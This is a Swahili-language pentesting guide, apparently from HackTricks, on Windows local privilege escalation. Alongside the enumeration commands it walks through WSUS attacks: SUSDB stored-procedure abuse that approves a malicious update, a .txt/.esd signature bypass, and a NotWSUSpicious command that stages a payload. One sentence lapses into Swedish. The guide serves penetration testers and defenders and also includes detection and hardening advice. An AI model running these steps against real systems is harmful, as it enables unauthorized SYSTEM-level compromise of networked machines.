# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Kupandisha Haki za Ndani katika Windows

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**Zana bora ya kutafuta njia za upandishaji wa ruhusa za ndani kwenye Windows:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

Ukurasa huu unajumlisha mbinu za jumla za kupandisha haki katika Windows kutoka kwenye miongozo kadhaa ya msingi.<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> Mtiririko wake wa vitendo wa kuorodhesha pia unatokana na warsha na orodha hakiki za jumuiya.<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup> Nyenzo za kihistoria kuhusu mashambulizi zinajumuisha wasilisho la DerbyCon kuhusu kupandisha haki katika Windows.<sup>[[5]](#references)</sup>

Kwa mapitio mafupi, tumia [orodha hakiki ya kupandisha haki za ndani](../checklist-windows-privilege-escalation.md).

## <span class="translation-source-anchor" id="initial-windows-theory"></span>Nadharia ya Awali ya Windows

### <span class="translation-source-anchor" id="access-tokens"></span>Tokeni za Ufikiaji

**Ikiwa hujui tokeni za ufikiaji za Windows ni nini, soma ukurasa ufuatao kabla ya kuendelea:**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL — DACL/SACL/ACE

**Angalia ukurasa ufuatao kwa maelezo zaidi kuhusu ACL — DACL/SACL/ACE:**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>Viwango vya Uadilifu

**Ikiwa hujui viwango vya uadilifu katika Windows ni nini, soma ukurasa ufuatao kabla ya kuendelea:**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Vidhibiti vya Usalama vya Windows

Kuna mambo mbalimbali katika Windows yanayoweza **kukuzuia kuorodhesha mfumo**, kutekeleza programu au hata **kutambua shughuli zako**. Unapaswa **kusoma** **ukurasa** ufuatao na **kuorodhesha** **ulinzi** **mifumo** hii yote kabla ya kuanza kuorodhesha njia za kupandisha haki:


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

Ufikiaji wa kimwili unaweza pia kutumiwa kubadilisha NVRAM ya UEFI nje ya mtandao na kuunda mlolongo wa DMA kabla ya kuwasha na wa kurekebisha kumbukumbu ya Windows `SYSTEM`:

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Ulinzi wa Msimamizi / Upandishaji wa kimya wa UIAccess

Michakato ya UIAccess inayoanzishwa kupitia `RAiLaunchAdminProcess` inaweza kutumiwa kufikia IL ya Juu bila maombi ya uthibitishaji, pale ukaguzi wa AppInfo wa njia salama unapokwepwa. Angalia mtiririko maalum wa kukwepa UIAccess/Ulinzi wa Msimamizi hapa:

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

Uenezaji wa mipangilio ya usajili wa ufikivu wa Secure Desktop unaweza kutumiwa kuandika ingizo lolote kwenye sajili ya SYSTEM (RegPwn):<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

Matoleo mapya ya Windows pia yalianzisha njia ya LPE ya **SMB kwenye mlango wowote** , ambapo uthibitishaji wa ndani wa NTLM wenye haki za juu huakisiwa kupitia muunganisho wa TCP wa SMB uliotumika tena:

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>Taarifa za Mfumo

Kwa orodha ya vipengee vya ndani kutoka kwenye kipindi cha PowerShell kilicho wazi, angalia [Uorodheshaji wa Windows kwa kutumia .NET](../basic-powershell-for-pentesters/dotnet-enumeration.md). Mifano hii inakamilisha ukaguzi ulio hapa chini bila kuanzisha programu tofauti za kuorodhesha.

### <span class="translation-source-anchor" id="version-info-enumeration"></span>Uorodheshaji wa maelezo ya toleo

Angalia kama toleo la Windows lina udhaifu wowote unaojulikana (pia angalia viraka vilivyosakinishwa).

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>Matumizi Mabaya ya Matoleo

[Tovuti hii](https://msrc.microsoft.com/update-guide/vulnerability) ni muhimu kwa kutafuta maelezo ya kina kuhusu udhaifu wa usalama wa Microsoft. Hifadhidata hii ina zaidi ya udhaifu 4,700 wa usalama, ikionyesha **eneo kubwa la mashambulizi** linalotokana na mazingira ya Windows.

**Kwenye mfumo**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _(Winpeas ina watson ndani yake)_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — hukusanya taarifa kuhusu toleo la mfumo wa uendeshaji, masasisho yaliyosakinishwa na udhaifu unaoweza kuhusika kulingana na taarifa za ushauri zilizochaguliwa; thibitisha bidhaa husika na masasisho yaliyotangulia kabla ya kuchukulia matokeo kuwa yanatumika.

Kwa matumizi mabaya ya ndani yanayohusu toleo mahususi, angalia **usanifu wa mchakato unaoendeshwa** pamoja na usanifu wa mfumo wa uendeshaji. Kwenye Windows ya biti 64, mchakato wa biti 32 huathiriwa na [uelekezaji upya wa mfumo wa faili wa WOW64](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector): `%windir%\System32` kwa kawaida huelekezwa kwenye saraka ya mfumo ya biti 32, huku `%windir%\Sysnative` ikiupa mchakato huo ufikiaji wa saraka asilia ya mfumo. Jina hili mbadala halipatikani kwa mchakato wa biti 64. Toleo la mfumo wa uendeshaji au uwezekano wa KB kukosekana havithibitishi kuwa udhaifu unaweza kutumiwa; linganisha toleo linaloendeshwa, sasisho lililosakinishwa au lililochukua nafasi ya jingine, usanifu wa mchakato, na masharti ya awali ya kutumia udhaifu huo na [taarifa ya usalama ya Microsoft](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032) kuhusu tatizo husika.

Kwa mfano wa uharibifu wa kumbukumbu ya huduma, tazama [vipengele vya mzunguko wa kumbukumbu ya pamoja vya MIDI vinavyodhibitiwa na mteja](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions). Vipengele vya nafasi kwenye stack vilivyochapishwa vinatumika tu kwa toleo lililojaribiwa; kufikia `LOCAL SERVICE` ni hatua tofauti na hatua ya baadaye ya [SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md) ya kupata `SYSTEM`.<sup>[[44]](#references)</sup>

**Kwenye mfumo wa ndani kwa kutumia taarifa za mfumo**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**Hazina za GitHub za matumizi mabaya:**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>Mazingira

Je, kuna taarifa zozote za kitambulisho/Juicy zilizohifadhiwa kwenye vigezo vya mazingira?

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>Historia ya PowerShell

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

Wasifu wa [PowerShell](../basic-powershell-for-pentesters/#powershell-profile-startup-injection) unaoweza kuandikwa ni kidokezo tofauti cha utekelezaji wakati wa kuanzisha; hakikisha kama mtumiaji mwenye ruhusa za juu zaidi kweli hupakia wasifu huo kabla ya kuuchukulia kuwa njia ya kupata ruhusa za juu.

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>Faili za nakala za PowerShell

Unaweza kujifunza jinsi ya kuwasha hili kwenye [https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts` ni mfano tu. [Sera ya kurekodi nakala za PowerShell](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription) kwa kawaida huandika kwenye folda ya Hati za kila mtumiaji, lakini mpangilio wa `OutputDirectory` au `Start-Transcript -OutputDirectory` unaweza kuelekeza faili kwenye folda ya pamoja au iliyofichwa. Kagua njia halisi ya kutoa faili na ACL ya faili kabla ya kukagua nakala: inaweza kuwa na hoja za amri na matokeo yake, ikiwemo taarifa za kitambulisho. Nakala inayosomeka ni kidokezo cha uchunguzi tu ikiwa maudhui yake yanaonyesha utambulisho wa kiwango cha juu unaoweza kutumiwa na utambulisho huo unaweza kuingia katika muktadha husika.

### <span class="translation-source-anchor" id="powershell-module-logging"></span>Uwekaji wa kumbukumbu za moduli za PowerShell

Maelezo ya utekelezaji wa mabomba ya PowerShell hurekodiwa, yakijumuisha amri zilizotekelezwa, miito ya amri na sehemu za hati. Hata hivyo, huenda maelezo kamili ya utekelezaji na matokeo yake yasinaswe.

Ili kuwezesha hili, fuata maagizo katika sehemu ya "Faili za nakala za shughuli" ya nyaraka, ukichagua **"Uwekaji wa kumbukumbu za moduli"** badala ya **"Unukuzi wa Powershell"**.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

Ili kutazama matukio 15 ya mwisho kutoka kwenye kumbukumbu za PowersShell, unaweza kutekeleza:

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell **Uwekaji wa kumbukumbu za vizuizi vya hati**

Rekodi kamili ya shughuli na maudhui yote ya utekelezaji wa hati hunaswa, kuhakikisha kwamba kila kizuizi cha msimbo hurekodiwa kinapoendeshwa. Mchakato huu huhifadhi kumbukumbu ya kina ya ukaguzi wa kila shughuli, yenye manufaa kwa uchunguzi wa kidijitali na uchanganuzi wa tabia hasidi. Kwa kurekodi shughuli zote wakati wa utekelezaji, maarifa ya kina kuhusu mchakato hutolewa.

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

Matukio ya kumbukumbu ya Kizuizi cha Hati yanaweza kupatikana katika Windows Event Viewer kwenye njia hii: **Application and Services Logs > Microsoft > Windows > PowerShell > Operational**.\
Ili kutazama matukio 20 ya mwisho, unaweza kutumia:

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>Mipangilio ya intaneti

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>Hifadhi

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

Mwongozo wa awali ulifupisha hatari kama ifuatavyo:

Unaweza kuhatarisha mfumo ikiwa masasisho yataombwa kwa kutumia http badala ya http**S** .

Mwisho wa WSUS unaotumia HTTP ni kidokezo cha uchunguzi kuhusu uwezekano wa kukatizwa kwa metadata ya masasisho. Unyonyaji pia hutegemea iwapo mteja anatumia seva hiyo ya WSUS, iwapo mshambulizi anaweza kukatiza au kudhibiti trafiki yake, na sera za mteja kuhusu uaminifu na usakinishaji wa masasisho. URL pekee haithibitishi utekelezaji wa msimbo. [Microsoft inapendekeza TLS kwa metadata ya WSUS](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus).

Anza kwa kuangalia ikiwa mtandao unatumia sasisho za WSUS zisizo za SSL kwa kuendesha yafuatayo katika cmd:

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

Au yafuatayo katika PowerShell:

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

Ukipata jibu kama mojawapo ya haya:

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

Na ikiwa `HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` au `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` ni sawa na `1`.

Taarifa ya awali kuhusu kutumika kwake ilikuwa:

Basi, **inaweza kunyonywa.** Ikiwa ingizo la mwisho la sajili ni sawa na 0, basi ingizo la WSUS litapuuzwa.

Wakati `UseWUServer` ni `1`, Windows Update hutumia huduma ya intraneti iliyosanidiwa. Hili linathibitisha sharti la awali kwa njia ya uingiliaji wa HTTP, lakini halithibitishi kuwa uingiliaji, kukubali masasisho hasidi au usakinishaji wenye mamlaka ya juu unawezekana. Ikiwa ni `0`, sera hiyo haichagui kituo hiki mahususi cha WSUS kilichosanidiwa.

Ili kutumia udhaifu huu unaweza kutumia zana kama vile: [Wsuxploit](https://github.com/pimps/wsuxploit), [pyWSUS ](https://github.com/GoSecure/pywsus)- Hizi ni hati za mashambulizi za MiTM zilizotengenezwa ili kuingiza masasisho ya 'uongo' kwenye trafiki ya WSUS isiyotumia SSL.

Soma utafiti hapa:

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**Soma ripoti kamili hapa**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/).<sup>[[33]](#references)</sup>\
Kimsingi, huu ndio upungufu unaotumiwa na hitilafu hii:

> Ikiwa tuna uwezo wa kurekebisha seva mbadala ya mtumiaji wetu wa ndani, na Windows Updates hutumia seva mbadala iliyosanidiwa katika mipangilio ya Internet Explorer, basi tuna uwezo wa kuendesha [PyWSUS](https://github.com/GoSecure/pywsus) ndani ili kuingilia trafiki yetu wenyewe na kutekeleza msimbo kwa kutumia akaunti yenye mamlaka ya juu kwenye kifaa chetu.
>
> Zaidi ya hayo, kwa kuwa huduma ya WSUS hutumia mipangilio ya mtumiaji wa sasa, pia itatumia hifadhi yake ya vyeti. Tukitengeneza cheti cha kujisaini kwa jina la mpangishaji wa WSUS na kuongeza cheti hiki kwenye hifadhi ya vyeti ya mtumiaji wa sasa, tutaweza kuingilia trafiki ya WSUS ya HTTP na HTTPS. WSUS haina mbinu zinazofanana na HSTS za kutekeleza uthibitishaji wa aina ya “amini mara ya kwanza” kwenye cheti. Ikiwa mtumiaji anaamini cheti kilichowasilishwa na kina jina sahihi la mpangishaji, huduma itakikubali.

Unaweza kutumia udhaifu huu kwa zana ya [**WSUSpicious**](https://github.com/GoSecure/wsuspicious) (itakapopatikana).

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>Matumizi mabaya ya masasisho yanayodhibitiwa na msimamizi wa WSUS

Kuna njia tofauti pale utambulisho wa sasa unapoweza **kuchapisha na kuidhinisha** masasisho kwenye seva ya WSUS. Kagua uanachama unaotumika katika kundi la seva la `WSUS Administrators` na ruhusa zozote za WSUS zilizokasimiwa, kisha tambua kundi la kompyuta za wateja ambalo lingepokea sasisho lililoidhinishwa. [Microsoft inahitaji haki za msimamizi wa WSUS ili kuidhinisha masasisho](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate), och [dokumenterar förtroenderelationen för publicering](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29): klienter måste lita på signeringscertifikatet som används för lokalt publicerat innehåll. Thibitisha kuwa sasisho linalohusika limetiwa saini na kukubaliwa, linatumika kwa kifaa lengwa, na limesakinishwa katika muktadha wenye mamlaka zaidi kabla ya kuchukulia hili kuwa njia ya kupata mamlaka zaidi. Thamani ya HTTP ya `WUServer` au jina la kundi pekee halithibitishi masharti hayo.

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>Matumizi mabaya ya masasisho maalum ya SUSDB: mizigo isiyotiwa saini kupitia `.txt`/`.esd`

Huu ni ukiukaji tofauti wa mpaka wa uaminifu na kuingilia muunganisho wa WSUS wa HTTP: sharti la awali ni kuwa na ufikiaji wa kutosha kwa **taratibu zilizohifadhiwa za hifadhidata ya WSUS (`SUSDB`)** ili kuchapisha na kuidhinisha sasisho maalum. Njia moja ya vitendo ya kuingia ni kupeleka akaunti ya kompyuta ya WSUS ya juu zaidi hadi kwenye seva tofauti ya MSSQL inayohifadhi `SUSDB`; sharti halisi hutegemea usanidi, hivyo kwanza orodhesha ruhusa za `EXECUTE` badala ya kudhani kuwa una haki za msimamizi wa SQL.<sup>[[38]](#references)[[39]](#references)</sup>

Kwa njia tofauti ya mashambulizi inayohamisha uthibitishaji wa mteja wa WSUS kutoka HTTP/8530 hadi LDAP, SMB, au AD CS, angalia [Kutumia vibaya WSUS HTTP kwa uhamishaji wa NTLM](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8).

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>Thibitisha uhamishaji kupitia hifadhidata ya nje na haki za taratibu

Katika mifumo ambamo WSUS hutumia Seva ya SQL ya nje, kwanza hakikisha kama akaunti ya seva ya WSUS inaweza kujithibitisha kwenye hifadhidata na kama uhamishaji wa NTLM unafika kwenye kisikilizaji hicho. Jukumu la SQL la seva linaweza kufichua taratibu za kuchapisha masasisho hata wakati uandishi wa moja kwa moja kwenye jedwali umekataliwa; kushindwa kwa `UPDATE` kwenye `SUSDB` hakuthibitishi kuwa uchapishaji umezuiwa. Kagua utambulisho unaotumika, uanachama wa jukumu na ruhusa za taratibu katika kipindi cha SQL kilichoidhinishwa kabla ya kujaribu sasisho maalum.<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

Ufafanuzi wa taratibu zinazotumika na `SoftwareDistributionPackage.xsd` iliyosakinishwa ni muhimu katika kuunda upya metadata halali ya sasisho. Kifurushi kikuu na kifurushi tegemezi cha payload kila kimoja kinahitaji `UpdateIdentity` (aina ya kipande `1`), `LocalizedProperties` (`4`), na `ExtendedProperties` (`2`); hifadhi kitambulisho cha marekebisho cha ndani kinachorejeshwa na kila mwito wa `spImportUpdate` na uhakikishe uhusiano wa kifurushi, dijesti, ukubwa, URL ya maudhui na marekebisho vinaendana. Huu ni mtiririko wa uchapishaji unaohifadhi hali, kwa hivyo mwito mmoja tu wa utaratibu uliohifadhiwa kufanikiwa si uthibitisho wa utekelezaji upande wa mteja.<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>Unda, lenga na uidhinishe sasisho

Mtiririko wa kazi wa sasisho maalum hutumia taratibu halali za WSUS kama API yenye mipaka ya uchapishaji. Mabadiliko muhimu ya hali ni:<sup>[[38]](#references)</sup>

| Hatua | Taratibu husika zilizohifadhiwa |
| --- | --- |
| Leta metadata ya sasisho | `spImportUpdate` |
| Hifadhi vipande vya XML vya masharti ya awali, vilivyowekwa katika lugha maalum na vilivyopanuliwa | `spSaveXMLFragment` |
| Husisha dijesti ya maudhui na URL inayodhibitiwa na mshambuliaji | `spSetBatchURL` |
| Orodhesha/unda kikundi cha kompyuta na umwongeze mteja | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| Idhinisha usakinishaji kwa kikundi hicho | `spDeployUpdate` pamoja na `@actionID = 0` na `@isAssigned = 1` |

Jina la faili, dijesti, ukubwa na kishughulikiaji cha `CommandLineInstallation` lazima vilingane katika metadata/vipande vilivyoletwa. Baada ya kuweka URL ya maudhui na kikundi lengwa, idhini ya mwisho hufanana na ifuatayo; tumia vitambulishi vipya vya sasisho, kikundi na uwekaji badala ya kutumia tena GUID za mfano.<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>Kukwepa saini kupitia kiendelezi

Kwa kawaida WSUS hukataa maudhui ya kiholela ya kutekelezeka ambayo hayajasainiwa. Katika `C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll`, hata hivyo, njia ya .NET `VerifyFile` huweka alama yake ya ukaguzi wa cheti kuwa false wakati jina la faili lililotolewa linaishia kwa `.txt` au `.esd`; `CheckCertificateSignature` hurukwa bila kwanza kuthibitisha kwamba baiti ni maandishi au picha halali ya ESD. Kwa hiyo, PE isiyobadilishwa yenye jina, kwa mfano, `payload.exe.txt` inaweza kupita ukaguzi wa maudhui na baadaye kuanzishwa na kidhibiti cha usakinishaji cha mstari wa amri cha sasisho. Hili ni hitilafu ya sera/mchanganyiko wa aina, si kughushi saini.<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>Uwekaji na uotomatishaji unaooana na BITS

Kuita `spDeployUpdate` huifanya WSUS ichukue maudhui yaliyosajiliwa. Chanzo lazima kitimize matarajio ya HTTP ya BITS: kuwa na URL inayofikika pekee hakutoshi, kwa sababu uhamishaji hutumia mtiririko wa awali wa `HEAD`/`GET` na maombi ya sehemu za baiti. Seva isiyoauni Range husababisha `EventId=364` ya ulandanishi wa WSUS, ikisema kuwa BITS inahitaji kichwa cha itifaki ya Range.<sup>[[39]](#references)</sup>

PoC ya utafiti [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) huzalisha SQL inayohitajika kwa mnyororo wa uingizaji/vipande/URL/kikundi/usambazaji, inajumuisha kiteja cha MSSQL kilichorekebishwa ili kuitekeleza, na huja na `BitsWebServer.py` kwa ajili ya kuweka maudhui. Utekelezaji wa chini kabisa katika maabara iliyoidhinishwa ni:<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>Utekelezaji bila uangalizi na udumishaji wa majaribio tena

Mwingiliano wa upande wa mteja hutegemea sera. `Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`, chaguo `4 - Auto download and schedule install`, hufanya sasisho lililoidhinishwa lipakuliwe na kusakinishwa kwa ratiba iliyosanidiwa bila mtumiaji kulichagua mwenyewe. Katika majaribio, mzigo ambao sasisho lake lilibaki katika hali ya kushindwa/kutokamilika ulitolewa tena mara moja baada ya mchakato wa kurudisha majibu kutoka kukamilika, kwa hiyo tabia ya kujaribu tena inaweza kuwa njia endelevu ya utekelezaji; hali hii huvutia umakini kwa sababu kiteja huonyesha hali ya sasisho lililoshindwa.<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>Mielekeo ya ugunduzi na uimarishaji wa usalama

Mielekeo muhimu ya upande wa seva na mteja katika mnyororo huu ni:<sup>[[39]](#references)</sup>

- Kagua utekelezaji katika `SUSDB` wa `spCreateTargetGroup`, `spSetBatchURL` na `spDeployUpdate`; chunguza vikundi vipya vya ulengaji, vyanzo vya maudhui vya nje, mizigo ya sasisho ya `.txt`/`.esd` na usambazaji uliofanywa na watendaji wasiotarajiwa (hasa akaunti zisizo za kompyuta).
- Kagua `C:\Program Files\Update Services\LogFiles` kwa `ContentSyncAgent`, `FileVerified`, `FileVerficationFailed` iliyoandikwa vibaya, na `EventId=364`; linganisha uthibitishaji na kiendelezi cha mzigo pamoja na saini ya maudhui badala ya kuamini kiambishi tamati.
- Tafuta hali ambapo usakinishaji wa Windows Update hushindwa na kujaribu tena mara kwa mara, pamoja na utekelezaji wa PE au shughuli zisizotarajiwa za michakato tanzu/mtandao kutoka kwa maudhui yenye majina ya `.txt` au `.esd`.
- Ingia sharti la Extended Protection for Authentication kwenye huduma ya hifadhidata inapoungwa mkono, na uzuie ufikiaji wa mtandao wa hifadhidata kwa seva ya WSUS na mifumo ya usimamizi iliyoidhinishwa pekee. Punguza na kagua haki za `EXECUTE` kwenye taratibu za sasisho maalum.

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>Visasishaji otomatiki vya wahusika wengine na IPC ya wakala (kupandisha mamlaka ya ndani)

Mawakala wengi wa biashara hutoa kiolesura cha IPC cha localhost na njia ya kusasisha yenye mamlaka ya juu. Ikiwa uandikishaji unaweza kulazimishwa kuelekezwa kwenye seva ya mshambulizi na kisasisishaji kikaamini CA ya msingi hasidi au ukaguzi dhaifu wa mtiaji saini, mtumiaji wa ndani anaweza kuwasilisha MSI hasidi ambayo huduma ya SYSTEM husakinisha. Tazama mbinu ya jumla (inayotokana na mnyororo wa Netskope stAgentSvc – CVE-2025-0309) hapa:


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532 (SYSTEM kupitia TCP 9401)

Maelezo ya awali yanayohusu toleo mahususi na dokezo la upelelezi yalikuwa:

Veeam B&R < `11.0.1.1261` hufichua huduma ya localhost kwenye **TCP/9401** inayochakata ujumbe unaodhibitiwa na mshambulizi, na kuruhusu amri holela kutekelezwa kama **NT AUTHORITY\SYSTEM**.<sup>[[12]](#references)</sup>

- **Upelelezi**: thibitisha kisikilizaji na toleo, kwa mfano, `netstat -ano | findstr 9401` na `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`.

